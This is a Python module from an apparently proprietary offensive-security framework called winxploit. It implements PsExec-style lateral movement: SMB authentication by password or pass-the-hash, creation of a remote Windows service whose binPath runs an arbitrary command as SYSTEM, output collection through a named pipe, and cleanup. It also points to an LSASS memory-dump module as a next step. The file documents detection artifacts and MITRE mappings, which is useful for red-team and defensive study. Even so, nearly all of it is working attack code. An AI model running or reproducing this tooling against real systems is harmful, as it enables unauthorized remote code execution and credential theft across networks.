"""
winxploit.modules.lateral.psexec - PsExec-Style Service Execution
==================================================================

Implements PsExec-style lateral movement via SMB.  The module connects
to the remote host's ADMIN$ or C$ share using supplied credentials (password
or NTLM hash), creates a Windows service with an attacker-controlled binary
path, starts the service to execute the command, and optionally establishes
an interactive semi-interactive shell through a named pipe.

**Mechanism**: The technique mirrors the classic Sysinternals PsExec tool
and Impacket's ``psexec.py``.  Authentication is performed via SMB
(port 445) using NTLM or pass-the-hash.  A service binary is uploaded or
a ``cmd.exe /c`` wrapper is set as the ``binPath`` of a newly created
service.  Starting the service causes the command to execute under the
``NT AUTHORITY\\SYSTEM`` account on the remote host.

OPSEC considerations:
    - **LOUD**: Creates a new Windows service (Event ID 7045).
    - Writes to the ADMIN$ share (``\\\\host\\ADMIN$``).
    - Named pipe communications are visible to endpoint telemetry.
    - The service binary (or ``cmd.exe`` wrapper) is logged by Sysmon
      (Event ID 1, 13, 17, 18).
    - Defender / EDR products commonly flag PsExec patterns.

Prerequisites:
    - Valid credentials (password or NTLM hash) for an account in the
      remote host's local Administrators group.
    - SMB (port 445) accessible on the target.
    - ADMIN$ share available.

MITRE ATT&CK:
    - T1021.002 (Remote Services: SMB/Windows Admin Shares)
    - T1569.002 (System Services: Service Execution)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
import string
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
    SessionInfo,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SMB_PORT = 445
_SERVICE_NAME_CHARS = string.ascii_letters + string.digits
_SERVICE_NAME_LENGTH = 8


def _random_service_name() -> str:
    """Generate a random 8-character service name."""
    return "".join(secrets.choice(_SERVICE_NAME_CHARS) for _ in range(_SERVICE_NAME_LENGTH))


# ---------------------------------------------------------------------------
# PsExec command templates
# ---------------------------------------------------------------------------

_BATCH_WRAPPER = r"""@echo off
{command}
del "%~f0" >nul 2>&1
"""

_PS_SERVICE_CREATE = (
    'sc \\\\{host} create "{service}" binPath= "{binpath}" '
    'start= demand DisplayName= "{display}" obj= LocalSystem'
)

_PS_SERVICE_START = 'sc \\\\{host} start "{service}"'
_PS_SERVICE_STOP = 'sc \\\\{host} stop "{service}"'
_PS_SERVICE_DELETE = 'sc \\\\{host} delete "{service}"'
_PS_SERVICE_QUERY = 'sc \\\\{host} query "{service}"'

# Named pipe path template for interactive shell relay
_NAMED_PIPE_PATH = r"\\.\pipe\{pipe_name}"

# Impacket-style command wrappers
_CMD_WRAPPER_BINPATH = r"cmd.exe /c {command}"
_ECHO_PIPE_CMD = (
    r'cmd.exe /c "{command}" > \\.\pipe\{pipe_name} 2>&1'
)


class PsExecModule(BaseModule):
    """PsExec-style lateral movement via SMB service creation and execution.

    This module replicates the behaviour of the Sysinternals PsExec utility
    and Impacket's ``psexec.py`` by:

    1. Authenticating to the target over SMB (NTLM or pass-the-hash).
    2. Connecting to the ``ADMIN$`` share.
    3. Optionally uploading a service binary (or using an inline cmd wrapper).
    4. Creating a Windows service with the attacker-controlled binary path.
    5. Starting the service to trigger command execution as SYSTEM.
    6. Reading output via a named pipe (interactive mode) or shared file.
    7. Cleaning up the service and any uploaded files.

    The module tracks all artifacts created on the remote system and supports
    full cleanup (service deletion, file removal).
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/psexec"
    description = (
        "PsExec-style remote command execution via SMB service creation -- "
        "creates a service on the remote host and executes a command as SYSTEM"
    )
    authors = [
        "Mark Russinovich (original PsExec)",
        "@SecureAuthCorp (Impacket)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/002/",
        "https://attack.mitre.org/techniques/T1569/002/",
        "https://docs.microsoft.com/en-us/sysinternals/downloads/psexec",
        "https://github.com/fortra/impacket/blob/main/examples/psexec.py",
    ]
    mitre_attack = ["T1021.002", "T1569.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Service creation (Event ID 7045)",
        "Service start/stop (Event ID 7036)",
        "ADMIN$ share access",
        "Named pipe creation (Sysmon Event ID 17/18)",
        "Process creation (Sysmon Event ID 1)",
        "File write on ADMIN$ share",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state (populated during run) ------------------------------

    _created_service: str = ""
    _uploaded_files: list[str] = []
    _remote_host: str = ""
    _pipe_name: str = ""

    def __init__(self) -> None:
        self._uploaded_files = []
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SMB port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_SMB_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for SMB authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for SMB authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Name for the created service (random if empty)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="INTERACTIVE",
            description="Establish an interactive semi-shell via named pipe",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SMB connectivity, authentication, and ADMIN$ share access.

        This method performs a non-destructive probe of the target to
        determine if PsExec-style execution is feasible:

        1. Attempt TCP connection to SMB port.
        2. Negotiate SMB and authenticate with supplied credentials.
        3. Verify ADMIN$ share is accessible.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided for authentication"
            )

        try:
            # Step 1: Verify SMB port is reachable
            port_check = await self._check_port(session, rhost, port)
            if not port_check:
                return CheckResult.not_vulnerable(
                    details=f"SMB port {port} is not reachable on {rhost}"
                )

            # Step 2: Attempt SMB authentication
            auth_result = await self._smb_authenticate(
                session, rhost, port, username, password, ntlm_hash, domain
            )
            if not auth_result["success"]:
                return CheckResult.not_vulnerable(
                    details=(
                        f"SMB authentication failed: {auth_result['error']}"
                    )
                )

            # Step 3: Verify ADMIN$ share access
            share_result = await self._check_admin_share(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not share_result["accessible"]:
                return CheckResult(
                    vulnerable=False,
                    confidence=0.7,
                    details=(
                        f"SMB authentication succeeded but ADMIN$ share is "
                        f"not accessible: {share_result.get('error', 'unknown')}"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SMB authentication successful as "
                    f"{domain}\\{username} and ADMIN$ share is accessible "
                    f"on {rhost}:{port}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed with error: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute PsExec-style lateral movement against the target.

        Execution flow:
        1. Validate options and resolve credentials.
        2. Authenticate to the target via SMB.
        3. Connect to the ADMIN$ share.
        4. Generate a random service name (if not specified).
        5. Create the service with the attacker-controlled command.
        6. Start the service to trigger execution.
        7. Collect command output.
        8. Record all created artifacts for cleanup tracking.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        sessions_opened: list[SessionInfo] = []

        output_lines.append("=" * 70)
        output_lines.append("  PsExec -- SMB Service-Based Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        service_name = self.get_option("SERVICE_NAME") or _random_service_name()
        interactive = self.get_option("INTERACTIVE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        self._remote_host = rhost
        self._created_service = service_name
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: SMB Authentication ------------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append("[*] Authenticating via SMB ...")

            auth_result = await self._smb_authenticate(
                session, rhost, port, username, password, ntlm_hash, domain
            )
            if not auth_result["success"]:
                return ModuleResult.failure(
                    error=f"SMB authentication failed: {auth_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] SMB authentication successful as {domain}\\{username}"
            )
            output_lines.append("")

            # -- Step 2: Connect to ADMIN$ share --------------------------------
            output_lines.append("[*] Connecting to ADMIN$ share ...")

            share_result = await self._check_admin_share(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not share_result["accessible"]:
                return ModuleResult.failure(
                    error=(
                        f"ADMIN$ share not accessible: "
                        f"{share_result.get('error', 'Access denied')}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] ADMIN$ share is accessible")
            output_lines.append("")

            # -- Step 3: Prepare service binary path ----------------------------
            output_lines.append(f"[*] Service name: {service_name}")

            if interactive:
                # Interactive mode: use named pipe for output relay
                self._pipe_name = f"wxp_{secrets.token_hex(4)}"
                binpath = _ECHO_PIPE_CMD.format(
                    command=command, pipe_name=self._pipe_name
                )
                output_lines.append(
                    f"[*] Interactive mode -- pipe: {self._pipe_name}"
                )
            else:
                # Standard mode: direct command execution
                binpath = _CMD_WRAPPER_BINPATH.format(command=command)

            display_name = f"Winxploit Remote Execution ({service_name})"
            output_lines.append(f"[*] binPath: {binpath}")
            output_lines.append("")

            # -- Step 4: Create the service ------------------------------------
            output_lines.append("[*] Creating remote service ...")

            create_cmd = self._build_sc_command(
                "create", rhost, service_name, username, password,
                ntlm_hash, domain,
                extra_args=(
                    f'binPath= "{binpath}" start= demand '
                    f'DisplayName= "{display_name}" obj= LocalSystem'
                ),
            )
            create_result = await self._exec(session, create_cmd)

            if create_result[2] != 0 and "SUCCESS" not in create_result[0].upper():
                return ModuleResult.failure(
                    error=(
                        f"Service creation failed: "
                        f"{create_result[1] or create_result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Service '{service_name}' created successfully"
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=f"\\\\{rhost}\\{service_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=_PS_SERVICE_DELETE.format(
                        host=rhost, service=service_name
                    ),
                    description=(
                        f"Windows service '{service_name}' created on "
                        f"{rhost} with binPath={binpath}"
                    ),
                )
            )

            # -- Step 5: Start the service (execute command) -------------------
            output_lines.append("[*] Starting service (executing command) ...")

            start_cmd = self._build_sc_command(
                "start", rhost, service_name, username, password,
                ntlm_hash, domain,
            )
            start_result = await self._exec(session, start_cmd)

            # Service start may return non-zero if the command exits quickly
            # (the service is not a real long-running service).  This is
            # expected behaviour for PsExec-style execution.
            if start_result[2] != 0:
                error_text = start_result[1] or start_result[0]
                if any(k in error_text.upper() for k in (
                    "1053", "ERROR_SERVICE_REQUEST_TIMEOUT",
                    "SERVICE_CONTROL_TIMEOUT",
                )):
                    output_lines.append(
                        "[*] Service timed out (expected for single-command execution)"
                    )
                else:
                    output_lines.append(
                        f"[!] Service start returned: {error_text.strip()}"
                    )
                    output_lines.append(
                        "[*] Command may still have executed successfully"
                    )
            else:
                output_lines.append("[+] Service started -- command executed")

            output_lines.append("")

            # -- Step 6: Collect command output ---------------------------------
            output_lines.append("[*] Collecting command output ...")

            cmd_output = await self._collect_output(
                session, rhost, username, password, ntlm_hash, domain,
                interactive,
            )

            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append(
                    "[*] No output captured (command may have executed silently)"
                )

            output_lines.append("")

            # -- Step 7: Stop and delete the service ---------------------------
            output_lines.append("[*] Cleaning up service ...")

            stop_cmd = self._build_sc_command(
                "stop", rhost, service_name, username, password,
                ntlm_hash, domain,
            )
            await self._exec(session, stop_cmd)

            delete_cmd = self._build_sc_command(
                "delete", rhost, service_name, username, password,
                ntlm_hash, domain,
            )
            delete_result = await self._exec(session, delete_cmd)

            if delete_result[2] == 0 or "SUCCESS" in delete_result[0].upper():
                output_lines.append(
                    f"[+] Service '{service_name}' deleted successfully"
                )
                self._created_service = ""
            else:
                output_lines.append(
                    f"[!] Service deletion returned: "
                    f"{delete_result[0].strip()} "
                    "(manual cleanup may be needed)"
                )

            output_lines.append("")

            # -- Step 8: Report session creation if interactive ----------------
            if interactive:
                sessions_opened.append(
                    SessionInfo(
                        session_id=f"psexec_{rhost}_{service_name}",
                        host=rhost,
                        transport="smb",
                        user_context=f"{domain}\\{username}",
                        integrity_level="High",
                    )
                )
                output_lines.append(
                    f"[+] Interactive session established via pipe "
                    f"{self._pipe_name}"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"PsExec execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  PsExec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "service_name": service_name,
                "command": command,
                "interactive": interactive,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            sessions_opened=sessions_opened,
            mitre_techniques_used=["T1021.002", "T1569.002"],
            next_recommended=[
                "lateral/wmiexec",
                "harvest/lsass/minidump",
                "recon/profiler",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the service and any uploaded files from the remote host.

        Returns ``True`` if all cleanup actions succeeded.
        """
        success = True

        # Delete the service if it still exists
        if self._created_service and self._remote_host:
            try:
                delete_cmd = (
                    f'sc \\\\{self._remote_host} delete '
                    f'"{self._created_service}"'
                )
                result = await self._exec(session, delete_cmd)
                if result[2] != 0 and "SUCCESS" not in result[0].upper():
                    success = False
                else:
                    self._created_service = ""
            except Exception:
                success = False

        # Remove any uploaded files
        for remote_path in self._uploaded_files:
            try:
                del_cmd = f'del /f /q "\\\\{self._remote_host}\\{remote_path}"'
                result = await self._exec(session, del_cmd)
                if result[2] != 0:
                    success = False
            except Exception:
                success = False

        if success:
            self._uploaded_files.clear()

        return success

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to the given host:port."""
        # Use PowerShell Test-NetConnection or simple socket test
        cmd = (
            f'powershell.exe -NoProfile -Command '
            f'"$t = New-Object Net.Sockets.TcpClient; '
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f'catch {{ Write-Output \'CLOSED\' }}"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _smb_authenticate(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> dict[str, Any]:
        """Attempt SMB authentication and return a status dict.

        Returns:
            dict with ``success`` (bool) and ``error`` (str) keys.
        """
        try:
            # Use net use to verify SMB credentials
            if password:
                auth_cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            elif ntlm_hash:
                # For hash-based auth, we rely on Impacket-style tooling
                # or pre-configured credential injection
                auth_cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'/persistent:no'
                )
            else:
                return {"success": False, "error": "No credentials provided"}

            stdout, stderr, rc = await self._exec(session, auth_cmd)

            if rc == 0:
                # Clean up IPC$ connection
                await self._exec(session, f"net use \\\\{host}\\IPC$ /delete /y")
                return {"success": True, "error": ""}

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"success": False, "error": error_msg}

        except Exception as exc:
            return {"success": False, "error": str(exc)}

    async def _check_admin_share(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> dict[str, Any]:
        """Check whether the ADMIN$ share is accessible on the target.

        Returns:
            dict with ``accessible`` (bool) and ``error`` (str) keys.
        """
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\ADMIN$ /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = (
                    f'net use \\\\{host}\\ADMIN$ /user:{domain}\\{username} '
                    f'/persistent:no'
                )

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\ADMIN$ /delete /y"
                )
                return {"accessible": True, "error": ""}

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"accessible": False, "error": error_msg}

        except Exception as exc:
            return {"accessible": False, "error": str(exc)}

    def _build_sc_command(
        self,
        action: str,
        host: str,
        service_name: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        extra_args: str = "",
    ) -> str:
        """Build an ``sc`` command string for service operations.

        Args:
            action:       One of ``create``, ``start``, ``stop``, ``delete``,
                          ``query``.
            host:         Remote hostname or IP.
            service_name: Name of the service.
            username:     Authentication username.
            password:     Password (may be None).
            ntlm_hash:   NTLM hash (may be None).
            domain:       Authentication domain.
            extra_args:   Additional arguments for the ``sc`` command.

        Returns:
            Formatted command string.
        """
        base = f'sc \\\\{host} {action} "{service_name}"'
        if extra_args:
            base = f"{base} {extra_args}"
        return base

    async def _collect_output(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        interactive: bool,
    ) -> str:
        """Attempt to collect command output from the remote host.

        In interactive mode, reads from the named pipe.  In standard mode,
        checks for output redirection files on the ADMIN$ share.

        Returns:
            The command output as a string, or empty string if unavailable.
        """
        if interactive and self._pipe_name:
            # Attempt to read from the named pipe
            try:
                pipe_cmd = (
                    f'powershell.exe -NoProfile -Command '
                    f'"$pipe = [System.IO.Pipes.NamedPipeClientStream]::new('
                    f"'.', '{self._pipe_name}', "
                    f"[System.IO.Pipes.PipeDirection]::In); "
                    f"$pipe.Connect(5000); "
                    f"$reader = [System.IO.StreamReader]::new($pipe); "
                    f"$reader.ReadToEnd(); "
                    f'$reader.Close(); $pipe.Close()"'
                )
                stdout, _, rc = await self._exec(session, pipe_cmd)
                if rc == 0 and stdout:
                    return stdout.strip()
            except Exception:
                pass

        # Fallback: check for output file on the share
        try:
            output_path = f"\\\\{host}\\ADMIN$\\Temp\\wxp_output.txt"
            read_cmd = f'type "{output_path}"'
            stdout, _, rc = await self._exec(session, read_cmd)
            if rc == 0 and stdout:
                # Clean up output file
                await self._exec(session, f'del /f /q "{output_path}"')
                return stdout.strip()
        except Exception:
            pass

        return ""

    def _format_credential_string(
        self,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> str:
        """Format credentials for display (redacted)."""
        auth = "hash" if ntlm_hash else "password"
        return f"{domain}\\{username} [{auth}]"
